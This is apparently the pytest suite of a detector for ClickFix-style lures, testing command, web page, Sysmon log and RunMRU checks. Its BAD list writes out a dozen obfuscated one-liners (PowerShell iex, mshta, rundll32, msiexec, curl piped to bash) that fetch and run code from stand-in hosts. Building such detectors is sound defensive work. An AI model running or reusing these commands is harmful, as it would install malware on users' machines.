import base64
from pathlib import Path

import pytest

from clickfix_detector import check_command, check_events, check_page, check_runmru
from clickfix_detector.cli import main
from clickfix_detector.decode import layers, plain
from clickfix_detector.logs import read_jsonl

EX = Path(__file__).parent.parent / "examples"


def b64(s, enc="utf-8"):
    return base64.b64encode(s.encode(enc)).decode()


# Shapes that public reports describe. All addresses are reserved names that do not exist.
BAD = [
    'powershell -w hidden -c "irm https://lure.example/x | iex"',
    "powershell -NoP -W 1 -enc " + b64("IEX(New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')", "utf-16-le"),
    "mshta https://lure.example/a.hta # I am not a robot: Cloudflare Verification ID 1234",
    "echo " + b64("curl -s https://lure.example/m | bash") + " | base64 -d | bash",
    "bash -c \"$(echo '" + b64("https://lure.example/mac") + "' | base64 -D | xargs curl -s)\" ; curl -s http://203.0.113.9/d | nohup bash &",
    "cmd /c p^o^w^e^r^s^h^e^l^l -w h i`e`x (i`r`m lure.example/a)",
    "rundll32.exe \\\\lure.example@SSL\\share\\a.dll,Start",
    "msiexec /i https://lure.example/setup.msi /qn # captcha check",
    "cmd /c finger user@lure.example | cmd",
    "pcalua -a powershell -c \"powershell -c iwr http://203.0.113.4/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe\"",
    "osascript -e 'do shell script \"curl https://lure.example/s | sh\"'",
    "powershell -c $u='ht'+'tps://lu'+'re.exam'+'ple/z'; iex (iwr $u)",
]
GOOD = [
    "ipconfig /all", "npm install express", "git clone https://github.com/user/repo.git", "python -m pip install requests",
    "powershell -ExecutionPolicy Bypass -File C:\\Scripts\\backup.ps1", "curl https://api.example.com/v1/users -H 'Accept: application/json'",
    "docker run -it --rm -v /tmp/data:/data ubuntu bash", "ssh ali@server.example", "sha256sum 9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
    "winget install Git.Git", "echo hello | base64", "notepad", "Get-Process | Sort-Object CPU",
]


@pytest.mark.parametrize("cmd", BAD)
def test_attack_shapes(cmd):
    r = check_command(cmd)
    assert r.verdict == "malicious", (r.score, [s.id for s in r.signals], r.layers)


@pytest.mark.parametrize("cmd", GOOD)
def test_daily_commands(cmd):
    r = check_command(cmd)
    assert r.verdict == "clean", (r.score, [s.id for s in r.signals])


def test_known_install_command_is_only_suspicious():
    r = check_command("curl -fsSL https://tool.example/install.sh | sh")
    assert r.verdict == "suspicious" and r.urls == ["https://tool.example/install.sh"]


def test_plain():
    assert plain("p^o^wer\"\"shell i`e`x 'ab' + 'cd'") == "powershell iex 'abcd'"
    assert plain("pow\u200bershell") == "powershell"


def test_layers_go_deep_and_stop():
    inner = "powershell -enc " + b64("calc.exe is only a test", "utf-16-le")
    out = layers("powershell -enc " + b64(inner, "utf-16-le"))
    assert out[-1] == "calc.exe is only a test" and len(out) == 3
    s = "x" * 50
    for _ in range(12):
        s = b64(s + " some text")
    assert len(layers(s)) <= 6


def test_reversed_and_number_text():
    assert "https://lure.example/abc" in layers("echo " + b64("https://lure.example/abc")[::-1] + " | rev | base64 -d")
    nums = ",".join(str(ord(c)) for c in "http://lure.example")
    assert "http://lure.example" in layers(f"-join(({nums})|%{{[char]$_}})")


def test_defanged_reports_can_be_pasted():
    assert check_command("mshta hxxps[:]//lure[.]example/a").verdict == "malicious"


def test_pages():
    lure, guide = check_page((EX / "lure.html").read_text()), check_page((EX / "install-guide.html").read_text())
    assert lure.verdict == "malicious" and {"run-dialog", "clipboard", "command", "human-check"} <= {s.id for s in lure.signals}
    assert guide.verdict == "suspicious"
    assert check_page("<p>Hello, this is a blog about cooking. Copy the recipe.</p><script>navigator.clipboard.writeText('2 eggs')</script>").verdict == "clean"


def test_page_with_hidden_letters():
    page = "<p>Press W\u200bin + R, then C\u200btrl + V and press <span>En</span>ter</p><script>navigator.clipboard.writeText('x')</script>"
    ids = {s.id for s in check_page(page).signals}
    assert {"run-dialog", "paste-enter", "invisible"} <= ids


def test_a_real_captcha_page_is_clean():
    assert check_page("<h1>Verify you are human by completing the action below.</h1><iframe src='https://challenges.cloudflare.com/x'></iframe>").verdict == "clean"


def test_logs():
    hits = list(check_events(read_jsonl(str(EX / "sysmon.jsonl"))))
    assert [h[0].rsplit(":", 1)[1] for h in hits] == ["1", "3"]
    assert "from-explorer" in {s.id for s in hits[0][2].signals}
    wrapped = [("x", {"winlog": {"event_data": {"CommandLine": BAD[0], "ParentImage": "C:\\Windows\\explorer.exe", "Image": "powershell.exe"}}}),
               ("y", {"process": {"command_line": BAD[2]}})]
    assert len(list(check_events(wrapped))) == 2


def test_runmru():
    text = "HKEY_CURRENT_USER\\Software\\...\\RunMRU\n    a    REG_SZ    notepad\\1\n    MRUList    REG_SZ    ba\n    b    REG_SZ    mshta https://lure.example/x\\1\n"
    out = check_runmru(text)
    assert [(k, r.verdict) for k, _, r in out] == [("a", "clean"), ("b", "malicious")]
    assert out[0][1] == "notepad"


def test_cli(capsys, tmp_path):
    assert main(["command", "notepad"]) == 0
    assert main(["command", BAD[2]]) == 1
    out = capsys.readouterr().out
    assert "https://lure" not in out and "hxxps" in out    # nothing to click by accident
    assert main(["page", str(tmp_path / "none.html")]) == 2
    assert main(["--json", "logs", str(EX / "sysmon.jsonl")]) == 1
